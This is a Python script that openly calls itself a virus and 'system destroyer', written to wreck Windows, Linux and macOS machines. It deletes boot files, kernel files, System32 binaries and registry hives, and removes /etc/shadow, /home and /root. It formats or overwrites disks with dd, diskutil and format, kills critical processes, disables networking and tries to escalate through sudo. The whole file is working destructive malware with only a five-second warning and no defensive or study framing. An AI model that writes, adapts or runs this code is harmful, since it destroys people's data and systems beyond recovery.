import os
import platform
import shutil
import subprocess
import sys
import ctypes
import time

os_name = platform.system()
destroyed_files = []
Errors = []

def check_admin():
    try:
        if os_name == "Windows":
            return ctypes.windll.shell32.IsUserAnAdmin() != 0
        else:
            return os.geteuid() == 0
    except:
        return False

def delete_files(path):
    global destroyed_files , Errors
    try:
        if os.path.isfile(path):
            os.remove(path)
            destroyed_files.append(f"Files: {path}")
            return True
        elif os.path.isdir(path):
            shutil.rmtree(path , ignore_errors=True)
            destroyed_files.append(f"Directories: {path}")
            return True
    except Exception as e:
        Errors.append(f"Failed to delete {path}: {e}")
        return False

def destroy_windows():
    print("Destroying windows...")
    Critical_path = [
        "C:\\Windows\\System32\\config",
        "C:\\Windows\\System32\\drivers",
        "C:\\Windows\\System32\\hal.dll",
        "C:\\Windows\\System32\\ntoskrnl.exe",
        "C:\\Windows\\System32\\winload.exe",
        "C:\\Windows\\System32\\winlogon.exe",
        "C:\\Windows\\System32\\lsass.exe",
        "C:\\Windows\\System32\\services.exe",
        "C:\\Windows\\System32\\svchost.exe",
        "C:\\Windows\\System32\\csrss.exe",
        "C:\\Windows\\System32\\smss.exe",
        "C:\\boot.ini",
        "C:\\bootmgr",
        "C:\\NTDETECT.COM"
    ]

    for path in Critical_path:
        if os.path.exists(path):
            delete_files(path)

    registry_keys = [
        "HKLM\\SYSTEM\\CurrentControlSet\\Control",
        "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        "HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        "HKLM\\SAM",
        "HKLM\\SECURITY"
    ]

    for key in registry_keys:
        subprocess.run(f'reg delete "{key}" /f', shell=True, capture_output=True)

    subprocess.run('bcdedit /delete {bootmgr} /f', shell=True, capture_output=True)
    subprocess.run('bcdedit /delete {default} /f', shell=True, capture_output=True)
    subprocess.run('format C: /Q /Y', shell=True, capture_output=True)

def destroy_linux():
    print("Destroying linux...")

    Critical_path = [
        "/boot",
        "/lib",
        "/lib64",
        "/usr/lib",
        "/usr/local/lib",
        "/etc/passwd",
        "/etc/shadow",
        "/etc/fstab",
        "/etc/hosts",
        "/etc/resolv.conf",
        "/bin",
        "/sbin",
        "/usr/bin",
        "/usr/sbin",
        "/var/log",
        "/var/lib",
        "/opt",
        "/home",
        "/root"
    ]

    for path in Critical_path:
        if os.path.exists(path):
            delete_files(path)

    kernel_files = [
        "/vmlinuz",
        "/initrd.img",
        "/boot/vmlinuz-*",
        "/boot/initrd.img-*",
        "/boot/grub",
        "/boot/efi"
    ]

    for kernel in kernel_files:
        subprocess.run(f'rm -rf {kernel}', shell=True, capture_output=True)

    subprocess.run('dd if=/dev/urandom of=/dev/sda bs=1M count=100', shell=True, capture_output=True)
    subprocess.run('dd if=/dev/zero of=/dev/sda bs=446 count=1', shell=True, capture_output=True)
    subprocess.run('systemctl disable --all', shell=True, capture_output=True)
    subprocess.run('update-rc.d -f remove all', shell=True, capture_output=True)

def destroy_mac():
    print("Destroying mac...")
    Critical_path = [
        "/System",
        "/Library",
        "/usr",
        "/bin",
        "/sbin",
        "/etc",
        "/var",
        "/private",
        "/Applications",
        "/Users",
        "/Volumes",
        "/.Spotlight-V100",
        "/.Trashes",
        "/cores",
        "/dev"
    ]

    for path in Critical_path:
        if os.path.exists(path):
            delete_files(path)

    subprocess.run('diskutil eraseDisk JHFS+ EMPTY /dev/disk0', shell=True, capture_output=True)
    subprocess.run('nvram -c', shell=True, capture_output=True)
    subprocess.run('rm -rf /System/Library/CoreServices/boot.efi', shell=True, capture_output=True)
    subprocess.run('rm -rf /usr/standalone/i386/boot.efi', shell=True, capture_output=True)

def destroy_network():
    print("Destroying network...")
    if os_name == "Windows":
        subprocess.run('netsh winsock reset', shell=True, capture_output=True)
        subprocess.run('netsh int ip reset', shell=True, capture_output=True)
        subprocess.run('ipconfig /release', shell=True, capture_output=True)
        subprocess.run('ipconfig /flushdns', shell=True, capture_output=True)
        subprocess.run('arp -d *', shell=True, capture_output=True)
        subprocess.run('route delete 0.0.0.0', shell=True, capture_output=True)
    else:
        subprocess.run('ip link set lo down', shell=True, capture_output=True)
        subprocess.run('ip link set eth0 down', shell=True, capture_output=True)
        subprocess.run('ip link set wlan0 down', shell=True, capture_output=True)
        subprocess.run('iptables -F', shell=True, capture_output=True)
        subprocess.run('iptables -X', shell=True, capture_output=True)
        subprocess.run('route delete default', shell=True, capture_output=True)
        subprocess.run('echo "" > /etc/resolv.conf', shell=True, capture_output=True)
        subprocess.run('systemctl stop NetworkManager', shell=True, capture_output=True)
        subprocess.run('systemctl stop networking', shell=True, capture_output=True)

def destroy_processes():
    print("Destroying processes...")
    critical_path = [
        "explorer.exe", "winlogon.exe", "lsass.exe", "services.exe",
        "init", "systemd", "bash", "sh", "sshd", "cron", "kworker",
        "WindowServer", "loginwindow", "Finder", "kernel_task"
    ]

    for path in critical_path:
        if os_name == "Windows":
            subprocess.run(f'taskkill /F /IM {path}', shell=True, capture_output=True)
        else:
            subprocess.run(f'pkill -9 {path}', shell=True, capture_output=True)
            subprocess.run(f'killall -9 {path}', shell=True, capture_output=True)

def destroy_files_systems():
    print("Destroying files systems...")

    if os_name == "Windows":
        subprocess.run('fsutil behavior set disablelastaccess 0', shell=True, capture_output=True)
        subprocess.run('chkdsk C: /F', shell=True, capture_output=True)
    else:
        subprocess.run('dd if=/dev/urandom of=/dev/sda bs=4096 count=1000', shell=True, capture_output=True)
        subprocess.run('dd if=/dev/urandom of=/dev/sdb bs=4096 count=1000', shell=True, capture_output=True)
        subprocess.run('dd if=/dev/zero of=/dev/sda bs=512 count=1', shell=True, capture_output=True)
        subprocess.run('dd if=/dev/zero of=/dev/sdb bs=512 count=1', shell=True, capture_output=True)

def run_virus():
    global destroyed_files , Errors
    print("""
        ⚠️ SYSTEM DESTROYER ACTIVATED ⚠️
        This will DESTROY your operating system!
        Press Ctrl+C to cancel (5 seconds)...
        """)
    time.sleep(5)

    if not check_admin():
        print("[!] Not running as admin/root! Some operations may fail.")

    if os_name == "Windows":
        destroy_windows()
    elif os_name == "Linux":
        destroy_linux()
    elif os_name == "Darwin":
        destroy_mac()

    destroy_processes()
    destroy_network()
    destroy_files_systems()

    print("\n" + "=" * 60)
    print(f"✅ Destroyed {len(destroyed_files)} files/folders")
    print(f"❌ {len(Errors)} errors occurred")
    print("\n--- Sample of destroyed items ---")
    for item in destroyed_files[:10]:
        print(f"  • {item}")
    print("=" * 60)

    print("[+] System destruction complete! GOODBYE! 👋")

if __name__ == "__main__":
    if os_name != "Windows":
        if os.geteuid() != 0:
            print("[!] Not running as root! Attempting to elevate...")
            subprocess.run(['sudo', sys.executable] + sys.argv, capture_output=True)
    run_virus()
